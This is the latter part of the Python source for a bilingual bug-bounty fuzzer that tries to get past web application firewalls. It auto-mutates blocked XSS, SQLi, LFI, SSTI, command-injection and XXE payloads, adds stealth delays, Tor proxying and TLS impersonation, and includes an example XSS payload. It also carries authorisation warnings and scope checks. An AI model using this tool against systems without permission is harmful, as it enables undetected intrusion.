            payloads = self.load_payloads(t)
            random.shuffle(payloads)
            print(col.bold("  [.] Fuzzing %d payloads (%s)" % (len(payloads), t.mode)))
            for pd in payloads:
                idx += 1
                pr = self.probe(sess, t, pd["p"], kind="payload",
                                tags=pd["tags"], base=base, progress=(idx, est))
                if sess.banned:
                    break
                if pr.verdict == "BLOCKED" and self.opts.mutate > 0 and self.mut_budget > 0:
                    self.mutate_loop(sess, t, pr, pd, base)
                if self.over_budget():
                    break
            if sess.banned:
                print(col.red("  [!] Stopping: possible IP ban (connection failures)."))
        self.summary(t, base)

    def mutate_loop(self, sess, t, pr, pd, base):
        col = self.col
        mode = t.mode
        techs = [name for name, cls, _fn in MUTATION_TECHS
                 if "all" in cls or mode in cls]
        techs = self.learner.order(techs)[: self.opts.mutate]
        for tech in techs:
            if self.mut_budget <= 0 or sess.banned or self.over_budget():
                break
            fn = MUT_FN[tech]
            try:
                mutated = fn(pr.value)
            except Exception:
                continue
            if not mutated or mutated == pr.value:
                continue
            self.mut_budget -= 1
            mpr = self.probe(sess, t, mutated, kind="mutation", tags=[tech],
                             base=base, parent=pr.value, mutation=tech)
            self.learner.record(tech, mpr.verdict == "ALLOWED")
            if mpr.verdict == "ALLOWED":
                print("        %s '%s' -> passed via %s" % (
                    col.green("[+] BYPASS:"), trunc(pr.value, 40), col.bold(tech)))
                break
            if mpr.verdict in ("TIMEOUT", "RESET"):
                break

    # ------------------------------ summary ------------------------------
    def token_analysis(self):
        stats = defaultdict(lambda: [0, 0])
        for r in self.results:
            if r.kind not in ("payload", "pair"):
                continue
            if r.verdict == "BLOCKED" or r.verdict == "CHALLENGE":
                for tg in r.tags:
                    stats[tg][0] += 1
            elif r.verdict == "ALLOWED":
                for tg in r.tags:
                    stats[tg][1] += 1
        always_blocked = [t for t, (b, a) in stats.items() if b >= 2 and a == 0]
        never_blocked = [t for t, (b, a) in stats.items() if a >= 2 and b == 0]
        return sorted(always_blocked), sorted(never_blocked)

    def summary(self, t, base=None):
        col = self.col
        print("\n" + col.bold("=" * 66))
        print(col.bold("  Summary / الملخص - ") + t.url_t)
        print(col.bold("=" * 66))
        if base:
            print("  Baseline : %s / %dB / %.1fs  (benign: %s)" % (
                base.status, int(base.length), base.elapsed,
                "ALLOWED" if not base.blocked_benign else "BLOCKED"))

        counts = defaultdict(int)
        for r in self.results:
            counts[r.verdict] += 1
        tested = len([r for r in self.results if r.kind in ("payload", "pair")])
        print("  Probes   : %d  |  " % tested +
              "  ".join("%s %d" % (col.green(k) if k == "ALLOWED" else
                                   col.red(k) if k == "BLOCKED" else k, v)
                        for k, v in sorted(counts.items())))

        # خريطة الحظر - قصة المستخدم: 1=1 محظور بينما a=a يمر
        pair_results = [r for r in self.results if r.kind == "pair"]
        if pair_results:
            print("\n  " + col.bold("WAF block map / خريطة الحظر")
                  + col.dim("  (benign %s -> ALLOWED)" % ", ".join(BENIGN_PROBES)))
            for r in pair_results:
                mark = col.red("BLOCKED") if r.verdict == "BLOCKED" else \
                       col.yellow(r.verdict) if r.verdict != "ALLOWED" else \
                       col.green("ALLOWED")
                print("    %-9s %s  %-38s %s" % (
                    mark, r.status, trunc(r.value, 36), col.dim(r.label)))
            blocked_pairs = [r for r in pair_results if r.verdict == "BLOCKED"]
            if blocked_pairs and not base.blocked_benign:
                print(col.dim("    -> the WAF blocks '%s' but lets benign values"
                              " like '%s' pass" %
                              (trunc(blocked_pairs[0].value, 30), BENIGN_PROBES[0])))

        # تحليل الرموز
        always_blocked, never_blocked = self.token_analysis()
        if always_blocked or never_blocked:
            print("\n  " + col.bold("Token analysis / تحليل الرموز"))
            if always_blocked:
                print("    %s : %s" % (col.red("always blocked"),
                                       ", ".join(always_blocked[:10])))
            if never_blocked:
                print("    %s : %s" % (col.green("never blocked"),
                                       ", ".join(never_blocked[:10])))

        # فعالية الطفرات (التعلّم)
        mstats = self.learner.stats()
        if mstats:
            print("\n  " + col.bold("Mutation learning / تعلم الطفرات"))
            for tech in sorted(mstats, key=lambda x: -mstats[x]["passed"]):
                s = mstats[tech]
                if s["tried"] == 0:
                    continue
                rate = "%.0f%%" % (100.0 * s["passed"] / s["tried"])
                mark = col.green if s["passed"] else col.dim
                print("    %-16s %s" % (tech, mark("%d/%d passed (%s)"
                                                   % (s["passed"], s["tried"], rate))))

        # النتائج المثمرة
        findings = [r for r in self.results if r.hits]
        if findings:
            print("\n  " + col.magenta(col.bold("FINDINGS / نتائج مثمرة (تحقق يدوياً قبل الإبلاغ)")))
            seen = set()
            for r in findings:
                key = (r.value, tuple(r.hits))
                if key in seen:
                    continue
                seen.add(key)
                print("    %s  %s" % (col.magenta("[!!]"), trunc(r.value, 46)))
                for h in r.hits:
                    print("          - %s" % h)
        else:
            print("\n  " + col.dim("No direct findings on this parameter"
                                   " - the mapping above still tells you what the WAF filters."))

        # الخطوات التالية
        print("\n  " + col.bold("Next steps / خطوات مقترحة"))
        for s in self.next_steps(t, always_blocked, never_blocked, findings):
            print("    - " + s)
        print("=" * 66)

        self.reports.append(self._build_report(t, base, counts, always_blocked,
                                               never_blocked, findings))

    def next_steps(self, t, always_blocked, never_blocked, findings):
        steps = []
        nb = set(never_blocked)
        if t.mode == "xss" and ({"<svg", "<img", "onload", "onerror", "confirm"} & nb):
            steps.append("WAF allows svg/img tags and handlers like onload/onerror - "
                         "craft the full chain manually (e.g. <svg onload=confirm(1)>) "
                         "and verify execution in a browser")
        if t.mode == "sqli" and ({"union select", "or", "quotes"} & nb):
            steps.append("SQL tokens pass - escalate carefully with sqlmap using "
                         "--tamper matching the winning mutation technique")
        if any(self.learner.passed.get(x) for x in self.learner.passed):
            winners = [x for x in self.learner.passed if self.learner.passed[x] > 0]
            steps.append("Winning mutation techniques: %s - apply the same "
                         "transformations when crafting your own payloads" %
                         ", ".join(winners))
        if findings:
            steps.append("Findings above are high-signal - reproduce each one "
                         "manually (Burp Repeater) before reporting")
        blocked_share = len([r for r in self.results
                             if r.kind == "payload" and r.verdict in ("BLOCKED", "CHALLENGE")])
        payloads_n = len([r for r in self.results if r.kind == "payload"])
        if payloads_n and blocked_share == payloads_n:
            steps.append("Everything is blocked on this parameter - try other params, "
                         "POST bodies, or custom headers (many WAFs only inspect "
                         "the query string)")
        elif payloads_n and blocked_share == 0:
            steps.append("No WAF blocking observed here - the parameter looks "
                         "unprotected; verify hits manually")
        steps.append("Re-test any bypass from a second IP to rule out "
                     "IP-reputation based blocking")
        return steps[:6]

    def _build_report(self, t, base, counts, always_blocked, never_blocked, findings):
        def pr_dict(r):
            return {"kind": r.kind, "value": r.value, "label": r.label,
                    "verdict": r.verdict, "status": r.status, "length": r.length,
                    "elapsed": round(r.elapsed, 2), "hits": r.hits, "tags": r.tags,
                    "mutation": r.mutation, "parent": r.parent}
        return {
            "tool": "GhostFuzz", "version": VERSION,
            "generated": time.strftime("%Y-%m-%d %H:%M:%S"),
            "target": {"url": t.url_t, "mode": t.mode, "method": t.method,
                       "data": t.data_t or None},
            "stealth": self.opts.stealth,
            "baseline": {"status": base.status if base else None,
                         "length": int(base.length) if base else None,
                         "benign_blocked": bool(base.blocked_benign) if base else None},
            "results": [pr_dict(r) for r in self.results],
            "summary": {
                "counts": dict(counts),
                "always_blocked": always_blocked,
                "never_blocked": never_blocked,
                "mutation_stats": self.learner.stats(),
                "findings": [{"value": r.value, "hits": r.hits} for r in findings],
            },
        }

    def _maybe_save_json(self):
        if not self.opts.json_out or not self.reports:
            return
        try:
            with open(self.opts.json_out, "w", encoding="utf-8") as f:
                json.dump({"targets": self.reports}, f, ensure_ascii=False, indent=2)
            print(self.col.green("[+] JSON report saved: %s" % self.opts.json_out))
        except OSError as e:
            print(self.col.red("[!] Cannot write JSON report: %s" % e))


# ---------------------------------------------------------------------------
# الواجهة التفاعلية / wizard
# ---------------------------------------------------------------------------
AR_DIGITS = str.maketrans("٠١٢٣٤٥٦٧٨٩", "0123456789")

BANNER = r"""
    .-.
   (o o)    GhostFuzz v""" + VERSION + r"""
   | O \    Smart WAF-aware fuzzer for bug bounty
   |   \    فاحص ذكي لسلوك جدران الحماية
   '---'    low-noise | auto-mutation | learns what bypasses
"""

LEGAL = ("  [!] LEGAL / تنبيه: للأهداف المصرح بها فقط (Bug Bounty داخل النطاق)"
         " - respect each program's rules & rate limits.")


def ask(prompt, default=""):
    try:
        s = input(prompt).strip().translate(AR_DIGITS)
    except EOFError:
        print("\n[!] No input available - exiting.")
        sys.exit(1)
    return s if s else default


def menu_choice(title, options, default="1"):
    """options: list of (label) strings, numbered from 1."""
    print(title)
    for i, o in enumerate(options, 1):
        print("  [%d] %s" % (i, o))
    while True:
        c = ask("  > اختيارك / choice [%s]: " % default, default)
        if c.isdigit() and 1 <= int(c) <= len(options):
            return int(c)


def inject_param(url, name):
    parts = urlparse(url)
    q = parse_qsl(parts.query, keep_blank_values=True)
    found, newq = False, []
    for k, v in q:
        if k == name:
            newq.append((k, "FUZZ"))
            found = True
        else:
            newq.append((k, v))
    if not found:
        newq.append((name, "FUZZ"))
    return parts._replace(query=urlencode(newq)).geturl()


def build_namespace(**kw):
    return argparse.Namespace(**kw)


def wizard():
    col = Palette(enabled=sys.stdout.isatty())
    print(BANNER)
    print(LEGAL)
    print()
    modes = [
        ("xss",     "XSS       - حقن السكربتات"),
        ("sqli",    "SQLi      - حقن SQL"),
        ("lfi",     "LFI       - تضمين الملفات المحلية"),
        ("redirect", "Redirect  - تحويل مفتوح"),
        ("ssti",    "SSTI      - حقن القوالب"),
        ("cmdi",    "CmdInj    - حقن الأوامر"),
        ("xxe",     "XXE       - كيانات XML الخارجية"),
        ("wafmap",  "WAF Map   - خريطة الجدار فقط (أزواج بريء/خطير)"),
        ("custom",  "Custom    - ملف payloads خاص بك"),
    ]
    idx = menu_choice(col.bold("نوع الثغرة التي تريد فحصها / What do you want to test?"),
                      [m[1] for m in modes])
    mode = modes[idx - 1][0]

    payload_file = ""
    if mode == "custom":
        payload_file = ask("  مسار ملف الـ payloads (سطر لكل payload) / payload file path: ")
        while not payload_file or not os.path.isfile(payload_file):
            payload_file = ask("  [!] الملف غير موجود، أعد الإدخال / file not found, path: ")
            if payload_file == "":
                sys.exit(1)

    raw = ask("\n  الرابط (ضع FUZZ مكان القيمة) أو ملف أهداف\n"
              "  URL with FUZZ in place, or a file of URLs\n"
              "  e.g. https://site.com/search?q=FUZZ\n  > ").strip()
    while not raw:
        raw = ask("  > ").strip()

    targets_urls = []
    if raw.lower().endswith(".txt") or (os.path.isfile(raw) and "://" not in raw):
        try:
            with open(raw, encoding="utf-8") as f:
                targets_urls = [l.strip() for l in f
                                if l.strip() and not l.strip().startswith("#")]
        except OSError as e:
            print(col.red("[!] Cannot read file: %s" % e))
            sys.exit(1)
        print("  [%d URLs loaded from %s]" % (len(targets_urls), raw))
    else:
        targets_urls = [raw]

    # معالجة الروابط بدون FUZZ
    allow_private = False
    final_urls = []
    for u in targets_urls:
        if "FUZZ" not in u:
            q = parse_qsl(urlparse(u).query, keep_blank_values=True)
            params = [k for k, _ in q]
            if params:
                print("\n  لم أجد FUZZ في: %s" % u)
                sel = menu_choice("  أي باراميتر نفحصه؟ / which parameter to fuzz?",
                                  [("%s (قيمته الحالية: %s)" % (k, v)) if v else k
                                   for k, v in q])
                u = inject_param(u, params[sel - 1])
            else:
                append = ask("  لا باراميترات في الرابط. نضيف ?q=FUZZ؟ / append ?q=FUZZ? [Y/n] ", "y")
                if append.lower() in ("y", "yes", ""):
                    u = u.rstrip("/") + "?q=FUZZ"
                else:
                    print("  [i] تم التجاوز / skipped")
                    continue
        # تحقق من الهدف (خاص/محلي/خارج النطاق)
        probe_ns = build_namespace(scope=None, allow_private=allow_private)
        err = check_target(u, probe_ns)
        if err and "private/localhost" in err:
            allow = ask("  [!] هدف محلي/خاص (%s). نسمح به للتجربة؟ / allow? [y/N] " % u,
                        "n")
            if allow.lower() in ("y", "yes"):
                allow_private = True
                err = None
        if err:
            print(col.red("  [!] skipped %s - %s" % (u, err)))
            continue
        final_urls.append(u)
    if not final_urls:
        print(col.red("[!] No usable targets."))
        sys.exit(1)

    method, data_t, json_mode = "GET", "", False
    m = menu_choice("\n  طريقة الطلب / Request method",
                    ["GET  (الافتراضي - الأقل إثارة للانتباه)",
                     "POST form   (body مثل user=FUZZ&pass=x)",
                     "POST JSON   (body مثل {\"q\": \"FUZZ\"})"])
    if m == 2:
        data_t = ask("  قالب الجسم / body template (ضع FUZZ): ", "user=FUZZ")
        method = "POST"
    elif m == 3:
        data_t = ask('  قالب JSON / JSON template (ضع FUZZ): ', '{"q": "FUZZ"}')
        method, json_mode = "POST", True

    s = menu_choice("\n  مستوى التخفي / Stealth level",
                    ["balanced  - متوازن (2-6 ثوان) [موصى به]",
                     "paranoid  - متطرف (8-22 ثانية) شبه غير مرئي",
                     "fast      - سريع (للاختبار المحلي فقط)"])
    stealth = ["balanced", "paranoid", "fast"][s - 1]

    mutate_on = ask("\n  تجربة طفرات تجاوز تلقائياً عند الحجب؟ / auto-mutate blocked payloads? [Y/n] ", "y")
    mutate = 6 if mutate_on.lower() in ("y", "yes", "") else 0

    redirect_host = "evil.com"
    if mode in ("redirect", "xxe"):
        redirect_host = ask("  نطاق التحويل الخاص بك / your redirect host [evil.com]: ",
                            "evil.com")

    opts = build_namespace(
        mode=mode, stealth=stealth, delay_range=STEALTH_LEVELS[stealth],
        mutate=mutate, redirect_host=redirect_host, proxy=None, cookies=None,
        impersonate=False, allow_private=allow_private, insecure=False,
        json_out=None, no_color=not sys.stdout.isatty(), timeout=15.0,
        max_requests=400, scope=None, seed=None, payload_file=payload_file)

    targets = [Target(url_t=u, mode=mode, data_t=data_t, json_mode=json_mode,
                      method=method) for u in final_urls]

    eng = Engine(opts, targets)
    pairs = eng.select_pairs(mode)
    est = eng.estimate(targets[0], pairs)
    avg = sum(opts.delay_range) / 2.0 + 0.8
    print("\n  %s ~%d طلب، مدة تقديرية ~%d دقيقة" %
          (col.bold("تقدير / estimate:"), est, max(1, int(est * avg / 60))))
    go = ask("  نبدأ؟ / start? [Y/n] ", "y")
    if go.lower() not in ("y", "yes", ""):
        print("  aborted.")
        return

    eng.run()

    if eng.reports:
        path = ask("\n  حفظ تقرير JSON؟ اكتب مساراً أو اضغط Enter للتخطي\n"
                   "  save JSON report? (path or Enter to skip): ")
        if path:
            opts.json_out = path
            eng._maybe_save_json()


# ---------------------------------------------------------------------------
# سطر الأوامر / CLI
# ---------------------------------------------------------------------------
def build_parser():
    p = argparse.ArgumentParser(
        prog="ghostfuzz",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        description=("GhostFuzz v%s - Smart WAF-aware fuzzer for bug bounty\n"
                     "فاحص ذكي لسلوك جدران الحماية: يرسم خريطة ما يحظره الـ WAF،"
                     " ويجرّب طفرات تجاوز ذكية، ويكتشف النتائج المثمرة.\n"
                     "Run without arguments for the interactive wizard."
                     % VERSION),
        epilog=("examples:\n"
                "  ghostfuzz.py -u \"https://site.com/?q=FUZZ\" -m xss\n"
                "  ghostfuzz.py -u \"https://site.com/search\" --param q -m sqli --stealth paranoid\n"
                "  ghostfuzz.py -l urls.txt -m xss --scope site.com\n"
                "  ghostfuzz.py -u \"https://site.com/login\" --data \"user=FUZZ&pass=x\" -m sqli\n"
                "  ghostfuzz.py -u \"https://site.com/?q=FUZZ\" -m xss -H \"X-Forwarded-For: FUZZ\"\n"
                "  ghostfuzz.py                                            # wizard"))
    p.add_argument("-u", "--url", help="target URL with FUZZ keyword in place")
    p.add_argument("-l", "--list", help="file of target URLs (one per line, # comments)")
    p.add_argument("-m", "--mode", choices=MODE_KEYS,
                   help="vuln class: xss sqli lfi redirect ssti cmdi xxe wafmap custom")
    p.add_argument("-p", "--payload-file", help="custom payloads file (for -m custom)")
    p.add_argument("--param", help="fuzz this param when URL has no FUZZ (e.g. q)")
    p.add_argument("--data", help="request body template with FUZZ (implies POST)")
    p.add_argument("--json-body", action="store_true",
                   help="send --data as JSON (Content-Type: application/json)")
    p.add_argument("-X", "--method", choices=["GET", "POST", "PUT", "PATCH"],
                   help="HTTP method (default: GET, or POST with --data)")
    p.add_argument("-H", "--header", action="append", default=[], metavar="H:V",
                   help="extra header, FUZZ allowed (repeatable)")
    p.add_argument("-b", "--cookies", help='cookies string, e.g. "session=abc; token=x"')
    p.add_argument("--stealth", choices=list(STEALTH_LEVELS), default="balanced",
                   help="delay between requests (default: balanced 2-6s)")
    p.add_argument("--delay", nargs=2, type=float, metavar=("LO", "HI"),
                   help="custom delay range in seconds (overrides --stealth)")
    p.add_argument("--mutate", type=int, default=6, metavar="N",
                   help="max mutation variants per blocked payload (default 6, 0=off)")
    p.add_argument("--no-mutate", action="store_true", help="disable auto-mutation")
    p.add_argument("--redirect-host", default="evil.com",
                   help="host used in open-redirect payloads (default evil.com)")
    p.add_argument("--scope", help="only test hosts ending with this domain (file mode)")
    p.add_argument("--proxy", help="proxy URL (http/socks5), e.g. socks5h://127.0.0.1:9050")
    p.add_argument("--impersonate", action="store_true",
                   help="use real-browser TLS fingerprint (needs curl_cffi)")
    p.add_argument("--allow-private", action="store_true",
                   help="allow localhost/private targets (local lab testing)")
    p.add_argument("--insecure", action="store_true", help="ignore TLS certificate errors")
    p.add_argument("--json", metavar="FILE", help="save JSON report to FILE")
    p.add_argument("--no-color", action="store_true", help="disable colored output")
    p.add_argument("--timeout", type=float, default=15.0, help="per-request timeout (s)")
    p.add_argument("--max-requests", type=int, default=400,
                   help="safety cap on requests per target (default 400)")
    p.add_argument("--seed", type=int, help="random seed (deterministic shuffling)")
    p.add_argument("--version", action="version", version="GhostFuzz " + VERSION)
    return p


def check_target(url, args):
    p = urlparse(url)
    if p.scheme not in ("http", "https"):
        return "URL must start with http:// or https://"
    if not p.hostname:
        return "cannot parse a host from the URL"
    if args.scope and not p.hostname.lower().endswith(args.scope.lower().lstrip(".")):
        return "out of scope (--scope %s)" % args.scope
    if not args.allow_private:
        try:
            ip = socket.gethostbyname(p.hostname)
            addr = ipaddress.ip_address(ip)
            if addr.is_private or addr.is_loopback or addr.is_link_local:
                return "private/localhost target - use --allow-private for local testing"
        except (socket.gaierror, ValueError):
            return "cannot resolve host"
    return None


def build_target(url, args):
    err = check_target(url, args)
    if err:
        return None, err
    header_ts = {}
    for h in args.header:
        if ":" in h:
            k, v = h.split(":", 1)
            header_ts[k.strip()] = v.strip()
    u = url
    if "FUZZ" not in u and "FUZZ" not in (args.data or "") \
            and not any("FUZZ" in v for v in header_ts.values()):
        if args.param:
            u = inject_param(u, args.param)
        else:
            return None, ("no FUZZ anywhere - put FUZZ in the URL "
                          "(...?q=FUZZ) or use --param")
    method = args.method or ("POST" if args.data else "GET")
    return Target(url_t=u, mode=args.mode, data_t=args.data or "",
                  json_mode=args.json_body, header_ts=header_ts, method=method), None


def main():
    parser = build_parser()
    args = parser.parse_args()

    if not args.url and not args.list:
        if sys.stdin.isatty():
            wizard()
        else:
            parser.print_help()
            print("\n[hint] no arguments and no interactive terminal -"
                  " try: ghostfuzz.py -u \"https://site.com/?q=FUZZ\" -m xss")
        return

    if not args.mode:
        parser.error("-m/--mode is required in CLI mode "
                     "(or run with no args for the wizard)")

    urls = []
    if args.url:
        urls.append(args.url)
    else:
        try:
            with open(args.list, encoding="utf-8") as f:
                urls = [l.strip() for l in f
                        if l.strip() and not l.strip().startswith("#")]
        except OSError as e:
            print("[!] Cannot read URL list: %s" % e)
            sys.exit(1)
    if not urls:
        print("[!] No targets found.")
        sys.exit(1)

    if args.mode == "custom" and not args.payload_file:
        parser.error("-m custom needs -p/--payload-file")

    if args.no_mutate:
        args.mutate = 0
    if args.delay:
        args.delay_range = tuple(args.delay)
    else:
        args.delay_range = STEALTH_LEVELS[args.stealth]
    args.json_out = args.json
    if args.seed is not None:
        random.seed(args.seed)

    targets, errors = [], []
    for u in urls:
        t, err = build_target(u, args)
        if t:
            targets.append(t)
        else:
            errors.append((u, err))
    for u, err in errors:
        print("[!] skipped %s - %s" % (u, err))
    if not targets:
        print("[!] No valid targets.")
        sys.exit(1)

    print(BANNER)
    print(LEGAL)
    if not sys.stdout.isatty():
        args.no_color = True

    Engine(args, targets).run()


if __name__ == "__main__":
    main()
